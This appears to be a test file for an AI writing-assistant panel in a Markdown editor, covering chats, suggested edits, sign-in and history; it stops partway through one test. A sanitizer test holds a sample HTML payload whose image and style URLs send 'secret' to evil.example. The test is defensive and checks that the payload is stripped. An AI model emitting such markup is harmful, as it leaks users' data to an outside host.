// @vitest-environment jsdom
import { EditorSelection, EditorState, type TransactionSpec } from "@codemirror/state";
import type { EditorView } from "@codemirror/view";
import { afterEach, beforeEach, describe, expect, it, vi } from "vitest";
import type { ClaudeEvent, ClaudeStatus, HistoryEntry, SavedChat } from "./api";

const mock = vi.hoisted(() => ({
  asks: [] as { id: number; system: string; prompt: string; label: string; onEvent: (e: ClaudeEvent) => void; resolve: () => void; reject: (e: unknown) => void }[],
  /** The saved history file, as the Rust side would hold it. */
  saved: [] as HistoryEntry[],
  outcomes: [] as [string, string][],
  clears: 0,
  edits: [] as { id: number; prompt: string; document: string; onEvent: (e: ClaudeEvent) => void; resolve: (doc: string | null) => void }[],
  cancels: [] as number[],
  statusCalls: 0,
  status: null as unknown,
  /** When set, status checks wait here until the test answers them. */
  gate: null as null | ((s: unknown) => void)[],
  logins: [] as { resolve: (ok: boolean) => void; reject: (e: unknown) => void }[],
  /** The saved conversations file, as the Rust side would hold it. */
  chats: [] as SavedChat[],
  loginCancels: 0,
}));

vi.mock("./api", () => ({
  api: {
    claudeAsk: (id: number, system: string, prompt: string, onEvent: (e: ClaudeEvent) => void, label = "") =>
      new Promise<void>((resolve, reject) => mock.asks.push({ id, system, prompt, label, onEvent, resolve, reject })),
    claudeEdit: (id: number, _system: string, prompt: string, document: string, onEvent: (e: ClaudeEvent) => void) =>
      new Promise<string | null>((resolve) => mock.edits.push({ id, prompt, document, onEvent, resolve })),
    claudeCancel: async (id: number) => { mock.cancels.push(id); },
    claudeStatus: async () => {
      mock.statusCalls++;
      if (mock.gate) { const g = mock.gate; return new Promise((r) => g.push(r)); }
      return mock.status;
    },
    claudeLogin: () => new Promise<boolean>((resolve, reject) => mock.logins.push({ resolve, reject })),
    claudeLoginCode: async () => {},
    claudeLoginCancel: async () => { mock.loginCancels++; },
    historyGet: async () => mock.saved.slice(),
    historyAdd: async (e: HistoryEntry) => { mock.saved.unshift({ ...e }); },
    historyOutcome: async (id: string, outcome: string) => {
      mock.outcomes.push([id, outcome]);
      const e = mock.saved.find((x) => x.id === id);
      if (e) e.outcome = outcome;
    },
    historyClear: async () => { mock.clears++; mock.saved = []; },
    chatsGet: async () => structuredClone(mock.chats),
    chatsPut: async (c: SavedChat) => { mock.chats = [structuredClone(c), ...mock.chats.filter((x) => x.id !== c.id)]; },
    chatsDelete: async (id: string) => { mock.chats = mock.chats.filter((x) => x.id !== id); },
    chatsClear: async () => { mock.chats = []; },
  },
}));

import { Assist, historyMatches, mergeHistory, sanitizeAnswer, slashMatches } from "./assist";
import { proposals, proposalsExtension } from "./assist-inline";

const SIGNED_IN: ClaudeStatus = {
  program: "/bin/claude", problem: null, loggedIn: true, authMethod: "claude.ai", email: "you@example.com", configDir: "/c", apiProvider: "firstParty",
};
const SIGNED_OUT: ClaudeStatus = { ...SIGNED_IN, loggedIn: false, email: null, authMethod: "none" };

/** Pending animation frames, run only when the test says so (a hidden window). */
let frames = new Map<number, FrameRequestCallback>();
let nextFrame = 1;

function setup(doc: string, from: number, to: number, opts: { preview?: string } = {}) {
  let state = EditorState.create({ doc, selection: EditorSelection.single(from, to), extensions: [proposalsExtension] });
  let assist!: Assist;
  /** The editor's own element: its find bar lives inside it. */
  const dom = document.createElement("div");
  const view = {
    dom,
    get state() { return state; },
    get hasFocus() { return flags.editorFocus; },
    get viewport() { return { from: 0, to: state.doc.length }; },
    focus() {},
    dispatch(spec: TransactionSpec) {
      const tr = state.update(spec);
      state = tr.state;
      assist.changed(tr.changes);
    },
  } as unknown as EditorView;
  const el = document.createElement("aside");
  el.hidden = true;
  const preview = document.createElement("div");
  preview.innerHTML = opts.preview ?? "";
  document.body.replaceChildren(el, preview, dom);
  const flags = { enabled: true, editorFocus: opts.preview === undefined, askToEnable: async () => false, drivesEditor: false, saveHistory: false, keepChats: true };
  assist = new Assist(el, {
    view: () => view,
    title: () => "notes.md",
    preview,
    previewShown: () => opts.preview !== undefined,
    editorShown: () => true,
    drivesEditor: () => flags.drivesEditor,
    enabled: () => flags.enabled,
    askToEnable: () => flags.askToEnable(),
    openLink() {},
    toast() {},
    shown() {},
    saveHistory: () => flags.saveHistory,
    keepChats: () => flags.keepChats,
  });
  void assist.loadChats();
  const q = <T extends HTMLElement>(sel: string) => el.querySelector<T>(sel)!;
  /** A visible button: not hidden itself, nor inside something hidden. */
  const button = (label: string) => [...el.querySelectorAll<HTMLButtonElement>("button")]
    .find((b) => b.textContent === label && !b.closest("[hidden]"));
  const input = () => q<HTMLTextAreaElement>(".as-input");
  const key = (opts: KeyboardEventInit) => input().dispatchEvent(new KeyboardEvent("keydown", { key: "Enter", ...opts }));
  /** Type a message and press Enter (Ctrl+Enter edits, Ctrl+Shift+Enter edits the document). */
  const say = (text: string, opts: KeyboardEventInit = {}) => { input().value = text; key(opts); };
  /** A quick action, the way it is typed: "/shorter" and Enter. */
  const quick = (action: string) => { input().value = `/${action}`; input().dispatchEvent(new Event("input")); key({}); };
  const pending = () => proposals(state);
  return {
    assist, el, preview, dom, flags, q, button, input, say, quick, pending, view,
    text: () => state.doc.toString(), setView: (s: EditorState) => { state = s; },
  };
}

const tick = () => new Promise((r) => setTimeout(r, 0));

/** Answer the newest request with `pieces`, then end it. */
async function answer(pieces: string[]) {
  const a = mock.asks[mock.asks.length - 1];
  for (const text of pieces) a.onEvent({ kind: "text", text });
  a.onEvent({ kind: "done", isError: false, result: pieces.join(""), cost: 0 });
  a.resolve();
  await tick();
  await tick(); // the conversation is saved once the outcome is drawn
}

beforeEach(() => {
  mock.saved = []; mock.outcomes = []; mock.clears = 0;
  mock.asks = []; mock.edits = []; mock.cancels = []; mock.statusCalls = 0; mock.status = SIGNED_IN; mock.logins = []; mock.loginCancels = 0; mock.gate = null; mock.chats = [];
  frames = new Map(); nextFrame = 1;
  vi.stubGlobal("requestAnimationFrame", (cb: FrameRequestCallback) => { const id = nextFrame++; frames.set(id, cb); return id; });
  vi.stubGlobal("cancelAnimationFrame", (id: number) => { frames.delete(id); });
});
afterEach(() => vi.unstubAllGlobals());

const runFrames = () => { const due = [...frames.values()]; frames.clear(); for (const cb of due) cb(0); };


describe("a conversation", () => {
  it("sends the earlier turns with a follow-up, so it knows what they referred to", async () => {
    const t = setup("A word here.", 2, 6);
    await t.assist.open();
    t.say("What does it mean?");
    expect(mock.asks[0].prompt).not.toContain("<conversation>");
    await answer(["It means **a unit of language**."]);
    t.say("Give an example");
    const p = mock.asks[1].prompt;
    expect(p).toContain("<conversation>");
    expect(p).toContain("<person>\nWhat does it mean?\n[About the selected text: \"word\"]\n</person>");
    expect(p).toContain("<you>\nIt means **a unit of language**.\n</you>");
    expect(mock.asks[1].system).toContain("continues a conversation");
    // Both exchanges stay in the thread, and it is named after the first.
    await answer(["Like this."]);
    expect(t.el.querySelectorAll(".as-msg.you")).toHaveLength(2);
    expect(t.q(".as-title").textContent).toBe("What does it mean?");
  });

  it("starts afresh with New, and the old one is still in Chats", async () => {
    const t = setup("A word here.", 2, 6);
    await t.assist.open();
    t.say("First question");
    await answer(["First answer."]);
    t.button("New")!.click();
    expect(t.el.querySelectorAll(".as-msg")).toHaveLength(0);
    t.say("Second question");
    expect(mock.asks[1].prompt).not.toContain("<conversation>");
    await answer(["Second answer."]);
    t.button("Chats")!.click();
    const old = [...t.el.querySelectorAll<HTMLButtonElement>(".as-chats button")].find((b) => b.textContent!.startsWith("First question"))!;
    old.click();
    expect(t.q(".as-thread").textContent).toContain("First answer.");
  });

  it("does not take a new question while one is being answered", async () => {
    const t = setup("A word here.", 2, 6);
    await t.assist.open();
    t.say("One");
    t.say("Two");
    expect(mock.asks).toHaveLength(1);
    expect(t.q(".as-note").textContent).toContain("Stop");
    expect(t.input().value).toBe("Two");
  });
});

describe("saved conversations", () => {
  it("are saved after each exchange, with what became of a suggestion", async () => {
    const t = setup("Wordy words.", 0, 5);
    await t.assist.open();
    t.say("What is wrong with it?");
    await answer(["It is **wordy**."]);
    expect(mock.chats).toHaveLength(1);
    expect(mock.chats[0].messages).toEqual([
      { role: "you", text: "What is wrong with it?", ctx: "❝ Wordy", note: "" },
      { role: "claude", text: "It is **wordy**.", ctx: "", note: "" },
    ]);
    t.quick("clearer");
    await answer(["Clear"]);
    expect(mock.chats[0].messages[3].note).toBe("Suggested edit: not reviewed.");
    t.button("Accept")!.click();
    expect(mock.chats[0].messages[3].note).toBe("Suggested edit: accepted.");
    expect(mock.chats[0].turns.at(-1)!.text).toContain("accepted the replacement");
  });

  it("stay deleted when Settings clears them while the panel holds a pending suggestion", async () => {
    const t = setup("Wordy words.", 0, 5);
    await t.assist.open();
    t.quick("clearer");
    await answer(["Clear"]);
    expect(mock.chats).toHaveLength(1);
    await t.assist.forgetChats();
    expect(mock.chats).toHaveLength(0);
    // The suggestion that was on screen is gone with its conversation, and
    // nothing the panel does next writes the old one back.
    expect(t.button("Accept")).toBeUndefined();
    t.say("Something new?");
    await answer(["New."]);
    expect(mock.chats).toHaveLength(1);
    expect(mock.chats[0].messages.map((m) => m.text)).not.toContain("Clear");
  });

  it("come back when mk starts, and the next question carries on from them", async () => {
    mock.chats = [{
      id: "c1", title: "Preamble", time: 5, doc: "notes.md",
      messages: [
        { role: "you", text: "Explain this", ctx: "❝ In that case", note: "" },
        { role: "claude", text: "A **vague** preamble.", ctx: "", note: "Suggested edit: accepted." },
      ],
      turns: [{ role: "you", text: "Explain this", ctx: "", note: "" }, { role: "claude", text: "A **vague** preamble.", ctx: "", note: "" }],
    }];
    const t = setup("A word here.", 2, 6);
    await tick();
    await t.assist.open();
    expect(t.q(".as-title").textContent).toBe("Preamble");
    expect(t.q(".as-msg.claude strong").textContent).toBe("vague");
    expect(t.q(".as-msg.claude").textContent).toContain("Suggested edit: accepted.");
    t.say("And in plain words?");
    expect(mock.asks[0].prompt).toContain("<you>\nA **vague** preamble.\n</you>");
    await answer(["It was too vague."]);
    expect(mock.chats).toHaveLength(1);
    expect(mock.chats[0].messages).toHaveLength(4);
  });

  it("can be deleted one by one or all at once", async () => {
    const t = setup("A word here.", 2, 6);
    await t.assist.open();
    t.say("One");
    await answer(["First."]);
    t.button("New")!.click();
    t.say("Two");
    await answer(["Second."]);
    expect(mock.chats.map((c) => c.title)).toEqual(["Two", "One"]);
    t.button("Chats")!.click();
    t.q<HTMLButtonElement>(".as-chat.on .as-chat-del").click();
    expect(mock.chats.map((c) => c.title)).toEqual(["One"]);
    expect(t.q(".as-title").textContent).toBe("One");
    t.button("Delete all")!.click();
    expect(mock.chats).toHaveLength(1);
    t.button("Delete all?")!.click();
    await tick();
    expect(mock.chats).toHaveLength(0);
    expect(t.el.querySelectorAll(".as-msg")).toHaveLength(0);
  });

  it("are not saved while keeping them is off", async () => {
    const t = setup("A word here.", 2, 6);
    t.flags.keepChats = false;
    await t.assist.open();
    t.say("One");
    await answer(["First."]);
    expect(mock.chats).toHaveLength(0);
  });
});

describe("an Ask that Claude answers with an edit", () => {
  const DOC = "Intro.\n\nIn that case a vague preamble could not cut down the wide words.\n";
  const from = DOC.indexOf("In that");
  const to = DOC.indexOf("\n", from);

  it("puts the replacement in the document to accept, and the next request hears it was accepted", async () => {
    const t = setup(DOC, from, to);
    await t.assist.open();
    t.say("do it, make it clearer");
    expect(mock.asks[0].system).toContain("<replacement>");
    await answer(["Led with the point.\n<replacement>\nA vague preamble could not narrow the clear words.\n</replacement>"]);
    expect(t.q(".as-msg.claude .as-out").textContent).toContain("Led with the point.");
    expect(t.pending()).toHaveLength(1);
    expect(t.text()).toBe(DOC);
    t.button("Accept")!.click();
    expect(t.text()).toBe("Intro.\n\nA vague preamble could not narrow the clear words.\n");
    expect(t.pending()).toHaveLength(0);
    // The new text is the context now, so "shorter" means it.
    expect(t.q(".as-ctx").textContent).toContain("A vague preamble");
    t.quick("shorter");
    expect(mock.asks[1].prompt).toContain("accepted the replacement");
    expect(mock.asks[1].prompt).toContain("<selection>A vague preamble could not narrow the clear words.</selection>");
  });

  it("is shown to copy, never applied, when nothing in the editor is selected", async () => {
    const t = setup(DOC, 0, 0);
    t.flags.editorFocus = false;
    await t.assist.open();
    t.say("Rewrite the second paragraph");
    expect(mock.asks[0].system).not.toContain("<replacement>");
    await answer(["Here it is.<replacement>New text.</replacement>"]);
    expect(t.pending()).toHaveLength(0);
    expect(t.q(".as-msg.claude .as-new").textContent).toBe("New text.");
    expect(t.q(".as-msg.claude").textContent).toContain("no place to put this");
    expect(t.text()).toBe(DOC);
  });

  it("is not offered for a preview selection, which has no place in the source", async () => {
    const t = setup(DOC, 0, 0, { preview: '<p data-line="2">In that case a vague preamble</p>' });
    const r = document.createRange();
    r.selectNodeContents(t.preview.querySelector("p")!);
    getSelection()!.removeAllRanges();
    getSelection()!.addRange(r);
    await t.assist.open();
    t.say("Is this right?");
    expect(mock.asks[0].system).not.toContain("<replacement>");
  });
});

describe("a suggested rewrite", () => {
  it("inserts the reviewed suggestion even when a late repaint fires", async () => {
    const doc = "First. Old wordy sentence here.\nNext line.";
    const from = doc.indexOf("Old");
    const t = setup(doc, from, doc.indexOf("\nNext") + 1); // selection ends with its newline
    await t.assist.open();
    t.quick("shorter");
    await answer(["```\n", "Short one.", "\n```"]);
    expect(t.pending()[0].insert).toBe("Short one.\n");
    // The window was hidden while it streamed: its frame runs only now.
    runFrames();
    t.button("Accept")!.click();
    expect(t.text()).toBe("First. Short one.\nNext line.");
  });

  it("follows edits elsewhere, and is dropped when its own text is edited", async () => {
    const doc = "Alpha beta.\nGamma delta.\n";
    const t = setup(doc, 0, 11);
    await t.assist.open();
    t.say("Make it formal", { ctrlKey: true });
    await answer(["Alpha and beta."]);
    t.view.dispatch({ changes: { from: doc.length, insert: "More.\n" } });
    expect(t.pending()).toHaveLength(1);
    t.view.dispatch({ changes: { from: 0, insert: ">" } });
    t.view.dispatch({ changes: { from: 3, insert: "x" } });
    expect(t.pending()).toHaveLength(0);
    expect(t.q(".as-item").dataset.state).toBe("stale");
    expect(t.button("Accept")).toBeUndefined();
    expect(t.text()).toBe(">Alxpha beta.\nGamma delta.\nMore.\n");
  });

  it("is left alone on Reject, and the history says so", async () => {
    const t = setup("Wordy words.", 0, 5);
    t.flags.saveHistory = true;
    await t.assist.open();
    t.quick("clearer");
    await answer(["Clear"]);
    t.button("Reject")!.click();
    expect(t.text()).toBe("Wordy words.");
    expect(mock.saved[0].outcome).toBe("discarded");
  });

  it("is shown in the preview too, and accepted from there", async () => {
    const doc = "# T\n\nWordy words.\n";
    const t = setup(doc, 5, 10, { preview: '<h1 data-line="0">T</h1><p data-line="2">Wordy words.</p>' });
    t.flags.editorFocus = true; // split view: selected in the editor
    await t.assist.open();
    t.say("Shorter please", { ctrlKey: true });
    await answer(["Short"]);
    const box = t.preview.querySelector<HTMLElement>(".as-pv")!;
    expect(box.previousElementSibling!.tagName).toBe("P");
    expect(box.querySelector(".as-pv-ins p")!.textContent).toBe("Short");
    [...box.querySelectorAll("button")].find((b) => b.textContent === "Accept")!.click();
    expect(t.text()).toBe("# T\n\nShort words.\n");
    expect(t.preview.querySelector(".as-pv")).toBeNull();
  });

  it("is dropped by a tab switch, and the card says why", async () => {
    const t = setup("Wordy words.", 0, 5);
    await t.assist.open();
    t.quick("clearer");
    await answer(["Clear"]);
    t.assist.docSwitched();
    expect(t.pending()).toHaveLength(0);
    expect(t.q(".as-card").textContent).toContain("another tab");
  });
});

describe("Ask Claude turned off", () => {
  it("sends nothing more once it is turned off, and closes", async () => {
    const t = setup("A word here.", 2, 6);
    await t.assist.open();
    t.flags.enabled = false;
    t.quick("explain");
    await tick();
    expect(mock.asks).toHaveLength(0);
    expect(t.assist.isOpen).toBe(false);
  });
});

describe("answers", () => {
  it("cannot load images or styles", () => {
    const html = sanitizeAnswer('<p>Hi <img src="https://evil.example/x?d=secret"><span style="background:url(https://evil.example/y)">there</span> <a href="https://ok.example">link</a></p>');
    expect(html).not.toMatch(/img|style|evil/);
    expect(html).toContain('href="https://ok.example"');
  });
});

describe("quick actions", () => {
  it("are found by what follows the slash", () => {
    expect(slashMatches("/").map(([a]) => a)).toEqual(["explain", "define", "clearer", "shorter", "formal", "fix"]);
    expect(slashMatches("/f").map(([a]) => a)).toEqual(["formal", "fix"]);
    expect(slashMatches("/fix it")).toEqual([]);
    expect(slashMatches("fix")).toEqual([]);
  });

  it("Esc closes the menu before the panel", async () => {
    const t = setup("A word here.", 2, 6);
    await t.assist.open();
    t.input().value = "/";
    t.input().dispatchEvent(new Event("input"));
    expect(t.q(".as-slash").hidden).toBe(false);
    expect(t.assist.escape()).toBe(true);
    expect(t.q(".as-slash").hidden).toBe(true);
    expect(t.assist.escape()).toBe(false);
  });
});

describe("Stop", () => {
  it("leaves a visible end state and no partial suggestion", async () => {
    const t = setup("Some text to shorten.", 0, 21);
    await t.assist.open();
    t.quick("shorter");
    mock.asks[0].onEvent({ kind: "text", text: "Some te" });
    t.button("Stop")!.click();
    expect(mock.cancels).toEqual([mock.asks[0].id]);
    expect(t.q(".as-msg.claude").textContent).toContain("Stopped.");
    expect(t.pending()).toHaveLength(0);
    // Told to the next request, so it does not think it answered.
    t.say("Why?");
    expect(mock.asks[1].prompt).toContain("[Stopped before answering.]");
  });

  it("Ctrl+J again while it answers keeps the answer coming", async () => {
    const t = setup("Some text.", 0, 4);
    await t.assist.open();
    t.quick("explain");
    await t.assist.open();
    expect(mock.cancels).toEqual([]);
    await answer(["about the text"]);
    expect(t.q(".as-msg.claude .as-out").textContent).toContain("about the text");
  });
});

describe("the context", () => {
  it("follows a new selection in the editor while the panel is open", async () => {
    const doc = "One two three.";
    const t = setup(doc, 0, 3);
    await t.assist.open();
    expect(t.q(".as-ctx").textContent).toContain("One");
    t.view.dispatch({ selection: { anchor: 4, head: 7 } });
    t.assist.selectionChanged();
    await new Promise((r) => setTimeout(r, 150));
    expect(t.q(".as-ctx").textContent).toContain("two");
    t.q<HTMLButtonElement>(".as-ctx-x").click();
    expect(t.q(".as-ctx").textContent).toBe("Whole document");
    t.say("Summarise");
    expect(mock.asks[0].prompt).not.toContain("<selection>");
  });
});

describe("signing in", () => {
  it("keeps the code box through a reopen and a tab switch, and closing cancels it", async () => {
    mock.status = SIGNED_OUT;
    const t = setup("Text.", 0, 4);
    await t.assist.open();
    await tick();
    t.button("Sign in…")!.click();
    await tick();
    expect(t.el.querySelector(".as-signin")).not.toBeNull();
    await t.assist.open();
    await tick();
    t.assist.docSwitched();
    expect(t.el.querySelector(".as-signin")).not.toBeNull();
    t.assist.close();
    expect(mock.loginCancels).toBe(1);
  });

  it("an older sign-in's outcome does not replace a newer one's card", async () => {
    mock.status = SIGNED_OUT;
    const t = setup("Text.", 0, 4);
    await t.assist.open();
    await tick();
    t.button("Sign in…")!.click();
    await tick();
    t.assist.close();
    await t.assist.open();
    await tick();
    t.button("Sign in…")!.click();
    await tick();
    // The first sign-in's CLI was ended, and only now says so.
    mock.logins[0].reject("cancelled");
    await tick();
    expect(t.el.querySelector(".as-signin")).not.toBeNull();
    expect(t.el.textContent).not.toContain("Sign-in cancelled");
  });
});

describe("a finished sign-in", () => {
  it("is not reported as failed when a newer account check overtakes its own", async () => {
    mock.status = SIGNED_OUT;
    const t = setup("Text.", 0, 4);
    await t.assist.open();
    await tick();
    t.button("Sign in…")!.click();
    await tick();
    mock.gate = [];
    mock.logins[0].resolve(true);
    await tick();
    // The sign-in's own check is waiting; the user presses Ctrl+J meanwhile.
    await t.assist.open();
    await tick();
    expect(mock.gate).toHaveLength(2);
    const [own, newer] = mock.gate;
    own(SIGNED_IN);
    await tick();
    expect(t.el.textContent).not.toContain("did not complete");
    newer(SIGNED_IN);
    await tick();
    expect(t.el.textContent).not.toContain("did not complete");
    expect(t.el.querySelector(".as-account")!.textContent).toBe("you@example.com");
  });
});

describe("the account", () => {
  it("is checked again each time the panel opens", async () => {
    const t = setup("Text.", 0, 4);
    await t.assist.open();
    await tick();
    t.assist.close();
    await t.assist.open();
    await tick();
    expect(mock.statusCalls).toBe(2);
  });
});

describe("what can be sent", () => {
  it("refuses a selection over the limit", async () => {
    const doc = "x".repeat(30_000);
    const t = setup(doc, 0, doc.length);
    await t.assist.open();
    expect(t.q(".as-note").textContent).toContain("at most");
    t.quick("explain");
    t.say("What is this?");
    await tick();
    expect(mock.asks).toHaveLength(0);
  });
});

describe("a selection made in the preview", () => {
  it("can be asked about but never rewritten", async () => {
    // Plain, unique text: even this is not traced back to the source for an edit.
    const doc = "Intro.\n\nI got the the package.\n";
    const t = setup(doc, 0, 0, { preview: '<p data-line="2">I got the the package.</p>' });
    const text = t.preview.querySelector("p")!.firstChild!;
    const r = document.createRange();
    r.setStart(text, 14);
    r.setEnd(text, 21);
    getSelection()!.removeAllRanges();
    getSelection()!.addRange(r);
    await t.assist.open();
    expect(t.q(".as-ctx").textContent).toContain("package");
    for (const a of ["clearer", "shorter", "formal", "fix"]) {
      t.quick(a);
      expect(t.q(".as-note").textContent).toContain("select it in the editor");
    }
    expect(mock.asks).toHaveLength(0);
    t.quick("explain");
    expect(mock.asks).toHaveLength(1);
    expect(mock.asks[0].prompt).toContain("<selection>package</selection>");
  });
});

describe("preview selections and stale editor selections", () => {
  const DOC = "# Title\n\nIntro.\n\n## Weather\n\nThe forecast was ephemeral.\n";

  function selectIn(node: Node, from: number, to: number) {
    const r = document.createRange();
    r.setStart(node, from);
    r.setEnd(node, to);
    getSelection()!.removeAllRanges();
    getSelection()!.addRange(r);
  }

  it("Ctrl+Enter sends no rewrite for a preview selection", async () => {
    const t = setup(DOC, 0, 0, { preview: '<p data-line="6">The forecast was ephemeral.</p>' });
    selectIn(t.preview.querySelector("p")!.firstChild!, 17, 26);
    await t.assist.open();
    t.say("Use a plainer word", { ctrlKey: true });
    await tick();
    expect(mock.asks).toHaveLength(0);
    expect(t.q(".as-note").textContent).toContain("not rewritten");
  });

  it("asks about a preview selection with the section it is in", async () => {
    const t = setup(DOC, 0, 0, { preview: '<p data-line="6">The forecast was ephemeral.</p>' });
    selectIn(t.preview.querySelector("p")!.firstChild!, 17, 26);
    await t.assist.open();
    t.quick("explain");
    expect(mock.asks[0].prompt).toContain('section "Weather"');
    expect(mock.asks[0].prompt).toContain("<selection>ephemeral</selection>");
  });

  it("an old selection in an editor that has lost focus is not rewritten", async () => {
    // The editor still holds "Intro." selected; the user has since clicked in the preview.
    const from = DOC.indexOf("Intro.");
    const t = setup(DOC, from, from + 6, { preview: "<p data-line=\"2\">Intro.</p>" });
    getSelection()!.removeAllRanges();
    await t.assist.open();
    expect(t.q(".as-ctx").textContent).toBe("Whole document");
    t.quick("clearer");
    expect(mock.asks).toHaveLength(0);
  });
});

describe("an editor selection when focus is not in the editor's text", () => {
  const DOC = "# Title\n\nThe forecast was ephemeral.\n";
  const from = DOC.indexOf("ephemeral");

  it("is used when Ctrl+J comes from the editor's find bar", async () => {
    const t = setup(DOC, from, from + 9);
    const find = document.createElement("input");
    t.dom.append(find);
    find.focus();
    t.flags.editorFocus = false; // CodeMirror counts only its text as focused
    await t.assist.open();
    expect(t.q(".as-ctx").textContent).toContain("ephemeral");
  });

  it("is used when Ctrl+J comes from mk's find bar, which selected it", async () => {
    const t = setup(DOC, from, from + 9);
    t.flags.editorFocus = false;
    t.flags.drivesEditor = true;
    await t.assist.open();
    expect(t.q(".as-ctx").textContent).toContain("ephemeral");
  });

  it("is used after the turn-on question, which takes focus while it is shown", async () => {
    const t = setup(DOC, from, from + 9);
    t.flags.enabled = false;
    t.flags.askToEnable = async () => {
      t.flags.editorFocus = false; // the dialog has the window
      t.flags.enabled = true;
      return true;
    };
    await t.assist.open();
    expect(t.q(".as-ctx").textContent).toContain("ephemeral");
  });
});

describe("Edit document", () => {
  const DOC = "# Notes\n\nOne teh.\nTwo.\nThree teh.\n";
  const FIXED = "# Notes\n\nOne the.\nTwo.\nThree the.\n";

  async function start(t: ReturnType<typeof setup>, instruction = "Fix the typos") {
    await t.assist.open();
    t.say(instruction, { ctrlKey: true, shiftKey: true });
    await tick();
  }

  async function finish(edited: string | null, said = "Fixed two typos.") {
    const e = mock.edits[mock.edits.length - 1];
    e.onEvent({ kind: "tool", name: "Read" });
    e.onEvent({ kind: "tool", name: "Edit" });
    e.onEvent({ kind: "text", text: said });
    e.onEvent({ kind: "done", isError: false, result: said, cost: 0 });
    e.resolve(edited);
    await tick();
  }

  it("sends the whole document and changes it only as each change is accepted", async () => {
    const t = setup(DOC, 0, 0);
    await start(t);
    expect(mock.edits[0].document).toBe(DOC);
    expect(mock.edits[0].prompt).toContain("Instruction: Fix the typos");
    await finish(FIXED);
    expect(t.pending()).toHaveLength(2);
    expect(t.q(".as-msg.claude .as-out").textContent).toContain("Fixed two typos.");
    expect(t.text()).toBe(DOC);
    t.button("Accept all")!.click();
    expect(t.text()).toBe(FIXED);
    expect(t.pending()).toHaveLength(0);
  });

  it("leaves out a change that was rejected", async () => {
    const t = setup(DOC, 0, 0);
    t.flags.saveHistory = true;
    await start(t);
    await finish(FIXED);
    t.el.querySelectorAll<HTMLElement>(".as-item")[1].querySelector<HTMLButtonElement>("button:not(.primary):not(.as-link)")!.click();
    t.button("Accept")!.click();
    expect(t.text()).toBe("# Notes\n\nOne the.\nTwo.\nThree teh.\n");
    expect(mock.saved[0].outcome).toBe("applied 1 of 2");
  });

  it("keeps what was typed while Claude worked, and leaves out a change to text that was edited", async () => {
    const t = setup(DOC, 0, 0);
    await start(t);
    // Typed above both changes, then on the line of the second one.
    t.view.dispatch({ changes: { from: 2, insert: "My " } });
    const at = t.text().indexOf("Three");
    t.view.dispatch({ changes: { from: at, insert: "And " } });
    await finish(FIXED);
    expect(t.pending()).toHaveLength(1);
    expect(t.q(".as-msg.claude").textContent).toContain("1 change was left out");
    t.button("Accept")!.click();
    expect(t.text()).toBe("# My Notes\n\nOne the.\nTwo.\nAnd Three teh.\n");
  });

  it("shows a failure and offers nothing to apply", async () => {
    const t = setup(DOC, 0, 0);
    await start(t);
    const e = mock.edits[0];
    e.onEvent({ kind: "done", isError: true, result: "Prompt is too long", cost: 0 });
    e.resolve(null);
    await tick();
    expect(t.q(".as-msg.claude").textContent).toContain("Prompt is too long");
    expect(t.pending()).toHaveLength(0);
  });

  it("says so when Claude changed nothing", async () => {
    const t = setup(DOC, 0, 0);
    await start(t);
    await finish(DOC, "Nothing needed changing.");
    expect(t.q(".as-msg.claude").textContent).toContain("Claude made no changes to the document.");
    expect(t.el.querySelector(".as-card")).toBeNull();
  });

  it("needs an instruction", async () => {
    const t = setup(DOC, 0, 0);
    await start(t, "");
    expect(mock.edits).toHaveLength(0);
    expect(t.q(".as-note").textContent).toBe("Say how to change the document first.");
  });

  it("a tab switch while Claude works drops its changes", async () => {
    const t = setup(DOC, 0, 0);
    await start(t);
    t.assist.docSwitched();
    await finish(FIXED);
    expect(t.pending()).toHaveLength(0);
    expect(mock.cancels).toContain(mock.edits[0].id);
  });
});

describe("history", () => {
  const items = (t: ReturnType<typeof setup>) => [...t.el.querySelectorAll<HTMLDetailsElement>(".as-hitem")];
  const openItem = (d: HTMLDetailsElement) => { d.open = true; d.dispatchEvent(new Event("toggle")); };

  it("keeps each answer of this run, newest first, without saving it while saving is off", async () => {
    const t = setup("A word here.", 2, 6);
    await t.assist.open();
    t.quick("explain");
    await answer(["It means **this**."]);
    expect(mock.asks[0].label).toBe("Explain · notes.md");
    t.say("Is it formal?");
    await answer(["Not very."]);
    t.button("History")!.click();
    await tick();
    expect(t.q(".as-main").hidden).toBe(true);
    const [newest, older] = items(t);
    expect(items(t)).toHaveLength(2);
    expect(newest.querySelector(".as-hwhat")!.textContent).toBe("Is it formal?");
    expect(older.querySelector(".as-hmeta")!.textContent).toContain("Explain · notes.md");
    openItem(older);
    expect(older.querySelector(".as-quote")!.textContent).toBe("word");
    expect(older.querySelector(".as-out strong")!.textContent).toBe("this");
    expect(mock.saved).toHaveLength(0);
    expect(t.q(".as-history .as-hint").textContent).toContain("Kept until mk closes");
  });

  it("saves when turned on, shows earlier runs' entries once, and records what became of a suggestion", async () => {
    mock.saved = [{ id: "old", time: 1, action: "define", doc: "other.md", selection: "w", question: "", answer: "a word", outcome: "" }];
    const t = setup("Some long wordy text.", 0, 20);
    t.flags.saveHistory = true;
    await t.assist.open();
    t.quick("shorter");
    await answer(["Short text"]);
    expect(mock.saved[0]).toMatchObject({ action: "shorter", selection: "Some long wordy text", answer: "Short text", outcome: "suggested", doc: "notes.md" });
    t.button("Accept")!.click();
    expect(mock.outcomes).toEqual([[mock.saved[0].id, "accepted"]]);
    t.button("History")!.click();
    await tick();
    expect(items(t).map((d) => d.querySelector(".as-hmeta")!.textContent!.split(" · ")[1])).toEqual(["Shorter", "Define"]);
    openItem(items(t)[0]);
    expect(items(t)[0].querySelector(".as-new")!.textContent).toBe("Short text");
    expect(items(t)[0].textContent).toContain("Accepted.");
  });

  it("is searched, and cleared only on a second click", async () => {
    const t = setup("A word here.", 2, 6);
    t.flags.saveHistory = true;
    await t.assist.open();
    t.quick("explain");
    await answer(["About apples."]);
    t.quick("define");
    await answer(["About pears."]);
    t.button("History")!.click();
    await tick();
    const search = t.q<HTMLInputElement>(".as-hsearch");
    search.value = "PEARS";
    search.dispatchEvent(new Event("input"));
    expect(items(t)).toHaveLength(1);
    t.button("Clear")!.click();
    expect(mock.clears).toBe(0);
    t.button("Clear all?")!.click();
    await tick();
    expect(mock.clears).toBe(1);
    expect(items(t)).toHaveLength(0);
    // Ctrl+J again goes back to the conversation.
    await t.assist.open();
    expect(t.q(".as-main").hidden).toBe(false);
  });

  it("does not record a failed or stopped request", async () => {
    const t = setup("A word here.", 2, 6);
    await t.assist.open();
    t.quick("explain");
    mock.asks[0].onEvent({ kind: "failed", code: "x", message: "boom" });
    mock.asks[0].resolve();
    await tick();
